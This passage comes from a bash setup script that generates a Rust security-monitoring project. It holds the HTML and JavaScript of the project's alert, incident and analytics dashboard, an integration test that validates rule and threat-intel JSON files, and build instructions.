    input,select,textarea { background:var(--bg); color:var(--text); border:1px solid var(--border); border-radius:6px; padding:6px 10px; font-size:12px; font-family:var(--sans); }
    textarea,code,.mono { font-family:var(--mono); }
    table { width:100%; border-collapse:collapse; }
    th,td { padding:9px 10px; text-align:left; border-bottom:1px solid var(--border); }
    th { font-size:11px; text-transform:uppercase; color:var(--muted); background:rgba(255,255,255,0.02); }
    tr.alert-row { cursor:pointer; } tr.alert-row:hover { background:rgba(56,189,248,0.05); }
    .pill { display:inline-block; padding:2px 7px; border-radius:4px; font-family:var(--mono); font-size:10px; font-weight:700; }
    .pill.CRITICAL { background:rgba(239,68,68,0.18); color:#fca5a5; border:1px solid rgba(239,68,68,0.45); }
    .pill.HIGH { background:rgba(249,115,22,0.18); color:#fdba74; border:1px solid rgba(249,115,22,0.45); }
    .pill.MEDIUM { background:rgba(234,179,8,0.18); color:#fde047; border:1px solid rgba(234,179,8,0.45); }
    .pill.LOW { background:rgba(34,197,94,0.16); color:#86efac; border:1px solid rgba(34,197,94,0.4); }
    .grid-2 { display:grid; grid-template-columns:repeat(auto-fit,minmax(360px,1fr)); gap:14px; }
    .view { display:none; } .view.active { display:block; }
    .bar-row { display:flex; align-items:center; gap:10px; margin-bottom:8px; }
    .bar-label { width:150px; font-family:var(--mono); font-size:11px; color:var(--muted); overflow:hidden; text-overflow:ellipsis; white-space:nowrap; }
    .bar-track { flex:1; background:var(--bg); height:10px; border-radius:999px; overflow:hidden; border:1px solid var(--border); }
    .bar-fill { height:100%; background:var(--accent); border-radius:999px; }
    .bar-count { width:36px; text-align:right; font-family:var(--mono); font-size:11px; }
    .drawer-backdrop { display:none; position:fixed; inset:0; background:rgba(0,0,0,0.6); z-index:40; justify-content:flex-end; }
    .drawer-backdrop.open { display:flex; }
    .drawer { width:min(560px,95vw); background:var(--panel); border-left:1px solid var(--border); height:100%; overflow-y:auto; padding:18px; display:flex; flex-direction:column; gap:14px; }
    pre.raw-box { background:var(--bg); border:1px solid var(--border); border-radius:6px; padding:10px; font-family:var(--mono); font-size:11px; white-space:pre-wrap; word-break:break-all; color:#cbd5e1; }
    .incident-card { background:var(--panel-2); border:1px solid var(--border); border-left:4px solid var(--crit); border-radius:6px; padding:12px 14px; margin-bottom:10px; }
    .tactic-chip { display:inline-block; background:rgba(56,189,248,0.12); border:1px solid rgba(56,189,248,0.35); color:var(--accent); padding:2px 8px; border-radius:999px; font-size:11px; margin-right:6px; margin-top:4px; }
  </style>
</head>
<body>
  <header>
    <div class="brand">RUST SENTINEL ENTERPRISE <span class="ver">v2.0.0</span></div>
    <div class="header-actions">
      <span id="wsBadge" class="badge-live offline"><span class="dot"></span>CONNECTING</span>
      <button class="danger" onclick="triggerSimulation()">Run Attack Sim</button>
      <a class="btn" href="/api/export/markdown" download>Export .MD</a>
      <a class="btn" href="/api/export/csv" download>Export .CSV</a>
      <button class="primary" onclick="refreshAll()">Refresh (R)</button>
    </div>
  </header>
  <nav class="tabs">
    <button class="active" data-tab="alerts" onclick="switchTab('alerts', this)">Live Alerts</button>
    <button data-tab="incidents" onclick="switchTab('incidents', this)">Incidents (Kill Chain)</button>
    <button data-tab="analytics" onclick="switchTab('analytics', this)">Analytics &amp; MITRE</button>
    <button data-tab="rules" onclick="switchTab('rules', this)">Rule Studio &amp; Regex Lab</button>
  </nav>
  <main>
    <div class="kpi-grid">
      <div class="kpi"><div class="label">Events / Sec (EPS)</div><div class="value accent" id="kpiEps">0.0</div></div>
      <div class="kpi"><div class="label">Total Events</div><div class="value" id="kpiEvents">0</div></div>
      <div class="kpi"><div class="label">Total Alerts</div><div class="value" id="kpiAlerts">0</div></div>
      <div class="kpi"><div class="label">Critical Alerts</div><div class="value crit" id="kpiCrit">0</div></div>
      <div class="kpi"><div class="label">High Alerts</div><div class="value high" id="kpiHigh">0</div></div>
      <div class="kpi"><div class="label">Active Incidents</div><div class="value crit" id="kpiInc">0</div></div>
      <div class="kpi"><div class="label">Dropped Events</div><div class="value" id="kpiDrop">0</div></div>
    </div>
    <section id="view-alerts" class="view active">
      <div class="card">
        <div class="card-header">
          <div class="card-title">Live Security Alert Feed</div>
          <div class="filters">
            <input id="searchBox" type="text" placeholder="Search IP, rule, raw log... (/)" oninput="renderAlerts()" style="width:240px" />
            <select id="sevFilter" onchange="renderAlerts()"><option value="">All Severities</option><option value="CRITICAL">CRITICAL</option><option value="HIGH">HIGH</option><option value="MEDIUM">MEDIUM</option><option value="LOW">LOW</option></select>
            <select id="statusFilter" onchange="renderAlerts()"><option value="">All Statuses</option><option value="NEW">NEW</option><option value="IN_PROGRESS">IN_PROGRESS</option><option value="RESOLVED">RESOLVED</option><option value="FALSE_POSITIVE">FALSE_POSITIVE</option></select>
          </div>
        </div>
        <div style="overflow-x:auto">
          <table><thead><tr><th>Time</th><th>Severity</th><th>Risk</th><th>Rule</th><th>MITRE</th><th>Source IP / Scope</th><th>Status</th><th>Incident</th></tr></thead>
          <tbody id="alertsBody"><tr><td colspan="8" style="color:var(--muted);text-align:center;padding:24px">Waiting for telemetry...</td></tr></tbody></table>
        </div>
      </div>
    </section>
    <section id="view-incidents" class="view"><div class="card"><div class="card-header"><div class="card-title">Correlated Multi-Stage Kill-Chain Incidents</div></div><div class="card-body" id="incidentsBody">No correlated incidents yet.</div></div></section>
    <section id="view-analytics" class="view"><div class="grid-2"><div class="card"><div class="card-header"><div class="card-title">Severity Distribution</div></div><div class="card-body" id="sevChart"></div></div><div class="card"><div class="card-header"><div class="card-title">Top Offending Source IPs</div></div><div class="card-body" id="topIpsChart"></div></div></div><div class="card"><div class="card-header"><div class="card-title">MITRE ATT&amp;CK Tactic Coverage</div></div><div class="card-body" id="mitreChart"></div></div></section>
    <section id="view-rules" class="view"><div class="grid-2"><div class="card"><div class="card-header"><div class="card-title">Interactive Regex Tester</div><button class="primary" onclick="testRegex()">Test Pattern</button></div><div class="card-body" style="display:flex;flex-direction:column;gap:10px"><input id="rxPattern" class="mono" placeholder="(?i)Failed password.*" /><textarea id="rxSamples" rows="5" placeholder="Paste sample log lines (one per line)..."></textarea><div id="rxResults" style="font-family:var(--mono);font-size:11px"></div></div></div><div class="card"><div class="card-header"><div class="card-title">Active Detection Rules</div><button onclick="reloadRules()">Hot Reload from Disk</button></div><div class="card-body" style="max-height:360px;overflow-y:auto" id="rulesBody"></div></div></div></section>
  </main>
  <div id="drawerBackdrop" class="drawer-backdrop" onclick="if(event.target===this) closeDrawer()">
    <div class="drawer">
      <div style="display:flex;justify-content:space-between;align-items:center"><h3 id="drawerTitle">Alert Forensics</h3><button onclick="closeDrawer()">Close (Esc)</button></div>
      <div id="drawerMeta" style="display:grid;grid-template-columns:1fr 1fr;gap:8px;font-size:12px"></div>
      <div><div style="color:var(--muted);font-size:11px;margin-bottom:4px">RAW LOG EVIDENCE</div><pre id="drawerRaw" class="raw-box"></pre></div>
      <div style="display:flex;flex-direction:column;gap:8px;border-top:1px solid var(--border);padding-top:12px">
        <div style="color:var(--muted);font-size:11px">ANALYST TRIAGE</div>
        <select id="triageStatus"><option value="NEW">NEW</option><option value="IN_PROGRESS">IN_PROGRESS</option><option value="RESOLVED">RESOLVED</option><option value="FALSE_POSITIVE">FALSE_POSITIVE</option></select>
        <input id="triageAssignee" placeholder="Assignee" />
        <textarea id="triageNotes" rows="3" placeholder="Investigation notes..."></textarea>
        <button class="primary" onclick="saveTriage()">Save Triage Update</button>
      </div>
    </div>
  </div>
  <script>
    let allAlerts=[], selectedAlert=null, reconnectDelay=1000;
    const esc = s => String(s??'').replace(/[&<>"']/g,c=>({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]));
    function switchTab(tab,btn){document.querySelectorAll('nav.tabs button').forEach(b=>b.classList.remove('active'));document.querySelectorAll('.view').forEach(v=>v.classList.remove('active'));btn.classList.add('active');document.getElementById('view-'+tab).classList.add('active');if(tab==='incidents')loadIncidents();if(tab==='analytics')loadStats();if(tab==='rules')loadRules();}
    async function loadStats(){try{const s=await (await fetch('/api/stats')).json();document.getElementById('kpiEps').textContent=s.eps.toFixed(1);document.getElementById('kpiEvents').textContent=s.total_events;document.getElementById('kpiAlerts').textContent=s.total_alerts;document.getElementById('kpiCrit').textContent=s.severity_counts.CRITICAL||0;document.getElementById('kpiHigh').textContent=s.severity_counts.HIGH||0;document.getElementById('kpiInc').textContent=s.open_incidents;document.getElementById('kpiDrop').textContent=s.dropped_events;renderBars('sevChart',Object.entries(s.severity_counts),s.total_alerts||1);renderBars('topIpsChart',s.top_ips||[],Math.max(1,...(s.top_ips||[]).map(x=>x[1])));renderBars('mitreChart',Object.entries(s.mitre_coverage),s.total_alerts||1);}catch(e){console.error(e);}}
    function renderBars(id,entries,maxVal){const el=document.getElementById(id);el.innerHTML=entries.length?entries.map(([l,c])=>`<div class="bar-row"><div class="bar-label" title="${esc(l)}">${esc(l)}</div><div class="bar-track"><div class="bar-fill" style="width:${Math.min(100,(c/maxVal)*100)}%"></div></div><div class="bar-count">${c}</div></div>`).join(''):'<div style="color:var(--muted)">No data yet.</div>';}
    async function loadAlerts(){try{allAlerts=await (await fetch('/api/alerts?limit=200')).json();renderAlerts();}catch(e){console.error(e);}}
    function renderAlerts(){const q=document.getElementById('searchBox').value.trim().toLowerCase(),sev=document.getElementById('sevFilter').value,st=document.getElementById('statusFilter').value;const f=allAlerts.filter(a=>(!sev||a.severity===sev)&&(!st||a.status===st)&&(!q||`${a.rule_name} ${a.rule_id} ${a.src_ip||''} ${a.raw_log}`.toLowerCase().includes(q)));document.getElementById('alertsBody').innerHTML=f.length?f.map(a=>`<tr class="alert-row" onclick="openDrawer(${a.id})"><td class="mono" style="color:var(--muted)">${new Date(a.timestamp).toLocaleTimeString()}</td><td><span class="pill ${a.severity}">${a.severity}</span></td><td class="mono">${a.risk_score}</td><td><strong>${esc(a.rule_name)}</strong> <span class="mono" style="color:var(--muted);font-size:11px">${esc(a.rule_id)}</span></td><td class="mono" style="font-size:11px">${esc(a.mitre_id)} · ${esc(a.mitre_tactic)}</td><td class="mono" style="font-size:11px">${esc(a.src_ip||'local')} <span style="color:var(--muted)">${esc(a.ip_scope||'')}</span></td><td class="mono" style="font-size:11px">${esc(a.status)}</td><td class="mono" style="color:var(--accent);font-size:11px">${esc(a.incident_id||'-')}</td></tr>`).join(''):'<tr><td colspan="8" style="color:var(--muted);text-align:center;padding:24px">No matching alerts.</td></tr>';}
    async function loadIncidents(){try{const l=await (await fetch('/api/incidents')).json();document.getElementById('incidentsBody').innerHTML=l.length?l.map(i=>`<div class="incident-card"><div style="display:flex;justify-content:space-between;align-items:center"><strong><span class="mono" style="color:var(--accent)">${esc(i.id)}</span> — ${esc(i.title)}</strong><span class="pill ${i.severity}">${i.severity} · RISK ${i.risk_score}/100</span></div><div style="color:var(--muted);font-size:12px;margin:4px 0">${esc(i.summary||'')}</div><div>${(i.tactics||[]).map(t=>`<span class="tactic-chip">${esc(t)}</span>`).join('')}</div></div>`).join(''):'<div style="color:var(--muted)">No multi-stage incidents yet.</div>';}catch(e){console.error(e);}}
    async function loadRules(){try{const r=await (await fetch('/api/rules')).json();document.getElementById('rulesBody').innerHTML=r.map(x=>`<div style="padding:8px 0;border-bottom:1px solid var(--border)"><div style="display:flex;justify-content:space-between"><strong>${esc(x.name)} <span class="mono" style="color:var(--muted);font-size:11px">(${esc(x.id)})</span></strong><span class="pill ${x.severity}">${x.severity}</span></div><div class="mono" style="font-size:11px;color:var(--muted);margin-top:3px;word-break:break-all">${esc(x.pattern)}</div></div>`).join('');}catch(e){console.error(e);}}
    async function reloadRules(){const res=await fetch('/api/rules/reload',{method:'POST'});const d=await res.json();alert(res.ok?`Reloaded ${d.rules_loaded} rules.`:`Error: ${d.error}`);loadRules();}
    async function testRegex(){const pattern=document.getElementById('rxPattern').value,sample_logs=document.getElementById('rxSamples').value.split('\n').filter(Boolean);const res=await fetch('/api/rules/test',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({pattern,sample_logs})});const out=document.getElementById('rxResults'),d=await res.json();out.innerHTML=!res.ok?`<span style="color:var(--crit)">Regex Error: ${esc(d.error)}</span>`:d.map(r=>`<div style="padding:6px;margin-top:4px;border-radius:4px;background:var(--bg);border:1px solid ${r.matched?'var(--low)':'var(--border)'}"><div>${r.matched?'MATCH':'MISS '} | ${esc(r.line)}</div>${Object.keys(r.captures).length?`<div style="color:var(--accent)">Captures: ${esc(JSON.stringify(r.captures))}</div>`:''}</div>`).join('');}
    async function triggerSimulation(){await fetch('/api/simulate',{method:'POST'});}
    function openDrawer(id){const a=allAlerts.find(x=>x.id===id);if(!a)return;selectedAlert=a;document.getElementById('drawerTitle').textContent=`${a.rule_name} (#${a.id})`;document.getElementById('drawerMeta').innerHTML=`<div><span style="color:var(--muted)">Severity:</span> <span class="pill ${a.severity}">${a.severity}</span></div><div><span style="color:var(--muted)">Risk:</span> <strong class="mono">${a.risk_score}/100</strong></div><div><span style="color:var(--muted)">MITRE:</span> <span class="mono">${esc(a.mitre_id)} (${esc(a.mitre_tactic)})</span></div><div><span style="color:var(--muted)">Source IP:</span> <span class="mono">${esc(a.src_ip||'local')}</span></div><div><span style="color:var(--muted)">Scope:</span> <span class="mono">${esc(a.ip_scope||'N/A')}</span></div><div><span style="color:var(--muted)">IOC:</span> <span class="mono">${esc(a.ioc_label||'None')}</span></div>`;document.getElementById('drawerRaw').textContent=a.raw_log;document.getElementById('triageStatus').value=a.status;document.getElementById('triageAssignee').value=a.assignee||'';document.getElementById('triageNotes').value=a.analyst_notes||'';document.getElementById('drawerBackdrop').classList.add('open');}
    function closeDrawer(){document.getElementById('drawerBackdrop').classList.remove('open');selectedAlert=null;}
    async function saveTriage(){if(!selectedAlert)return;const body={status:document.getElementById('triageStatus').value,assignee:document.getElementById('triageAssignee').value||null,analyst_notes:document.getElementById('triageNotes').value||null};const res=await fetch(`/api/alerts/${selectedAlert.id}`,{method:'PATCH',headers:{'Content-Type':'application/json'},body:JSON.stringify(body)});if(res.ok){Object.assign(selectedAlert,body);renderAlerts();closeDrawer();}}
    function connectWs(){const proto=location.protocol==='https:'?'wss:':'ws:';const ws=new WebSocket(`${proto}//${location.host}/ws/live`);const badge=document.getElementById('wsBadge');ws.onopen=()=>{reconnectDelay=1000;badge.className='badge-live';badge.innerHTML='<span class="dot"></span>LIVE';};ws.onmessage=ev=>{try{const msg=JSON.parse(ev.data);if(msg.type==='alert'){allAlerts.unshift(msg.data);if(allAlerts.length>250)allAlerts.pop();renderAlerts();loadStats();}else if(msg.type==='incident_updated'){loadIncidents();loadStats();}else if(msg.type==='telemetry'){document.getElementById('kpiEps').textContent=msg.data.eps.toFixed(1);document.getElementById('kpiEvents').textContent=msg.data.total_events;document.getElementById('kpiDrop').textContent=msg.data.dropped;}}catch(e){console.error(e);}};ws.onclose=()=>{badge.className='badge-live offline';badge.innerHTML='<span class="dot"></span>RECONNECTING';setTimeout(connectWs,reconnectDelay);reconnectDelay=Math.min(reconnectDelay*2,15000);};}
    function refreshAll(){loadStats();loadAlerts();loadIncidents();}
    document.addEventListener('keydown',e=>{if(e.key==='Escape')closeDrawer();if(e.key==='/'&&document.activeElement.tagName!=='INPUT'&&document.activeElement.tagName!=='TEXTAREA'){e.preventDefault();document.getElementById('searchBox').focus();}if((e.key==='r'||e.key==='R')&&document.activeElement.tagName!=='INPUT'&&document.activeElement.tagName!=='TEXTAREA')refreshAll();});
    refreshAll(); connectWs();
  </script>
</body>
</html>
EOF

# 18. tests/integration_tests.rs
cat << 'EOF' > "$PROJECT_DIR/tests/integration_tests.rs"
use std::path::Path;

#[test]
fn rules_directory_validates_all_json_files() {
    let dir = Path::new("rules");
    assert!(dir.exists(), "rules/ directory must exist");
    let mut count = 0usize;
    for entry in std::fs::read_dir(dir).unwrap() {
        let path = entry.unwrap().path();
        if path.extension().and_then(|s| s.to_str()) == Some("json") {
            let content = std::fs::read_to_string(&path).unwrap();
            let parsed: serde_json::Value = serde_json::from_str(&content)
                .unwrap_or_else(|e| panic!("Invalid JSON in {:?}: {}", path, e));
            let arr = parsed.as_array().expect("Each rule file must contain a JSON array");
            for rule in arr {
                let pattern = rule.get("pattern").and_then(|v| v.as_str()).unwrap();
                regex::Regex::new(pattern)
                    .unwrap_or_else(|e| panic!("Invalid regex in {:?}: {}", path, e));
                count += 1;
            }
        }
    }
    assert!(count >= 8, "Expected at least 8 rules, found {}", count);
}

#[test]
fn threat_intel_json_is_valid() {
    let path = Path::new("intel/threat_intel.json");
    assert!(path.exists(), "intel/threat_intel.json must exist");
    let content = std::fs::read_to_string(path).unwrap();
    let arr: Vec<serde_json::Value> = serde_json::from_str(&content).unwrap();
    assert!(!arr.is_empty(), "Threat intel feed should not be empty");
}
EOF

echo "=== Setup complete! ==="
echo "Next steps:"
echo "  cd \"$PROJECT_DIR\""
echo "  cargo test"
echo "  cargo build --release"
echo "  sudo ./target/release/rust-sentinel-enterprise --from-start --simulate"
echo "  Open http://127.0.0.1:8080 in your browser."
